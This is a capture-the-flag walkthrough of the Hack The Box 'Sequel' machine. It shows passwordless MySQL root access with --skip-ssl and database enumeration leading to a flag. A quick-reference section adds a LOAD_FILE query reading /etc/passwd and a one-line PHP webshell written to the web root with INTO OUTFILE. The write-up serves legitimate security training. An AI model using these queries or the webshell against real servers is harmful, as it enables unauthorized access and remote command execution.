# Sequel — Hack The Box (Starting Point)

**OS:** Linux  
**Difficulty:** Very Easy  
**IP:** 10.129.X.X  

---

## Summary

Sequel is a very easy Linux machine from the HTB Starting Point track. It exposes a **MySQL (MariaDB)** service on port 3306 that allows root login without a password. After connecting, database enumeration reveals a flag stored in a table within the `htb` database. The key challenge is knowing to use the `--skip-ssl` flag to bypass TLS/SSL connection errors that occur with the default MySQL client configuration.

---

## Attack Chain

```
Nmap Scan → MySQL (MariaDB) on port 3306
  → Connect as root with no password (--skip-ssl)
    → Enumerate databases → found 'htb'
      → Enumerate tables → found 'config' and 'users'
        → SELECT * FROM config → flag
```

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -Pn 10.129.X.X
```

| Port | Service | Version |
|------|---------|---------|
| 3306 | MySQL | MariaDB (unnamed version) |

Only one port is open — MySQL/MariaDB listening on its default port.

### Understanding MySQL/MariaDB

MySQL is the world's most popular open-source relational database. MariaDB is a community-developed fork that maintains full compatibility. They share the same client tools, wire protocol, and SQL syntax. In penetration testing, you interact with both using the same `mysql` command-line client.

**Common MySQL ports:**
| Port | Usage |
|------|-------|
| 3306 | Default MySQL/MariaDB |
| 33060 | MySQL X Protocol (newer) |

---

## Exploitation — MySQL Anonymous Root Login

### First Connection Attempt (Fails)

```bash
mysql -h 10.129.X.X -u root
```

This fails with a TLS/SSL handshake error:
```
ERROR 2026 (HY000): SSL connection error: error:00000000:lib(0):func(0):reason(0)
```

### Successful Connection with --skip-ssl

```bash
mysql -h 10.129.X.X -u root --skip-ssl
```

**Why `--skip-ssl` is needed:** The MySQL client tries to negotiate a TLS connection by default. When the server's SSL configuration is misconfigured or uses self-signed certificates that the client rejects, the connection fails. The `--skip-ssl` flag tells the client to connect over plaintext, bypassing the TLS handshake entirely. This is a common gotcha on HTB machines and in real-world scenarios with poorly configured databases.

### Database Enumeration

Once connected, follow the standard MySQL enumeration methodology — databases → tables → columns → data:

**Step 1: List all databases**
```sql
SHOW DATABASES;
```

Output:
```
+--------------------+
| Database           |
+--------------------+
| htb                |
| information_schema |
| mysql              |
| performance_schema |
+--------------------+
```

The three system databases (`information_schema`, `mysql`, `performance_schema`) are default MySQL databases. The `htb` database is custom and worth investigating.

**Step 2: Select the target database and list tables**
```sql
USE htb;
SHOW TABLES;
```

Output:
```
+---------------+
| Tables_in_htb |
+---------------+
| config        |
| users         |
+---------------+
```

**Step 3: Examine table structure**
```sql
DESCRIBE config;
DESCRIBE users;
```

**Step 4: Dump data**
```sql
SELECT * FROM config;
SELECT * FROM users;
```

The flag is stored in the `config` table.

---

## Flags

| Flag | Location |
|------|----------|
| flag | `htb.config` table in MySQL |

---

## MySQL Quick Reference

### Connection

```bash
# Standard connection
mysql -h <TARGET> -u <USER> -p'<PASSWORD>'

# No password
mysql -h <TARGET> -u <USER>

# Skip SSL (for TLS errors)
mysql -h <TARGET> -u <USER> --skip-ssl

# Execute a single query
mysql -h <TARGET> -u <USER> -e "SHOW DATABASES;"
```

### Enumeration Queries

| Command | Purpose |
|---------|---------|
| `SHOW DATABASES;` | List all databases |
| `USE <database>;` | Select a database |
| `SHOW TABLES;` | List tables in current database |
| `DESCRIBE <table>;` | Show column names and types |
| `SELECT * FROM <table>;` | Dump all rows |
| `SELECT @@version;` | Show MySQL/MariaDB version |
| `SELECT user();` | Show current user |
| `SELECT host, user FROM mysql.user;` | List all MySQL users |
| `SELECT * FROM information_schema.tables;` | All tables across all databases |

### Post-Exploitation Queries

```sql
-- Read files from disk (requires FILE privilege)
SELECT LOAD_FILE('/etc/passwd');

-- Write files to disk (requires FILE privilege + secure_file_priv not set)
SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/shell.php';

-- Check current privileges
SHOW GRANTS;
SHOW GRANTS FOR CURRENT_USER();
```

---

## Key Takeaways

- **MySQL Anonymous Root Login** — A MySQL server allowing root login with no password is a common misconfiguration. Always attempt `mysql -h <target> -u root` during enumeration when port 3306 is open
- **`--skip-ssl` Flag** — When you get TLS/SSL handshake errors connecting to MySQL, add `--skip-ssl` to bypass the encryption negotiation. This is a frequent gotcha on HTB machines and in real-world environments with self-signed certificates
- **MariaDB vs MySQL** — MariaDB is a community-developed fork of MySQL. They share the same wire protocol and client tools; the `mysql` command works for both. You can distinguish them with `SELECT @@version;`
- **Systematic Database Enumeration** — Follow a methodical approach: `SHOW DATABASES` → `USE db` → `SHOW TABLES` → `DESCRIBE table` → `SELECT * FROM table`. Always check non-default databases first, as they likely contain application data
- **MySQL File Operations** — With the `FILE` privilege, MySQL can read files (`LOAD_FILE()`) and write files (`INTO OUTFILE`). This can be used to read `/etc/passwd`, write webshells, or exfiltrate data
